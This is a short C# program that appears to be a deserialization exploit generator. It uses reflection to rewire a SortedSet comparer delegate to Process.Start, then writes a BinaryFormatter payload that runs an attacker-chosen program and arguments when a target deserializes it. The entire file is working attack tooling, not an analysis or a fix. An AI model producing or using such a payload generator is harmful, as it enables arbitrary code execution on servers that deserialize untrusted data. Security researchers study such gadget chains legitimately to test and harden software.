using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization.Formatters.Binary;

class GadgetGen4 {
    static void Main(string[] args) {
        string fileName = args[0];
        string arguments = args[1];
        string outFile = args[2];
        var d = new Comparison<string>(String.Compare);
        var comp = Comparer<string>.Create(d);
        var set = new SortedSet<string>(comp);
        set.Add(arguments);
        set.Add(fileName);
        var fi = typeof(MulticastDelegate).GetField("delegates", BindingFlags.NonPublic | BindingFlags.Instance);
        fi.SetValue(d, new Delegate[] { new Func<string, string, Process>(Process.Start) });
        var bf = new BinaryFormatter();
        using (var ms = new MemoryStream()) {
            bf.Serialize(ms, set);
            File.WriteAllBytes(outFile, ms.ToArray());
        }
        Console.WriteLine("[+] " + outFile + " (" + new FileInfo(outFile).Length + " bytes)");
    }
}
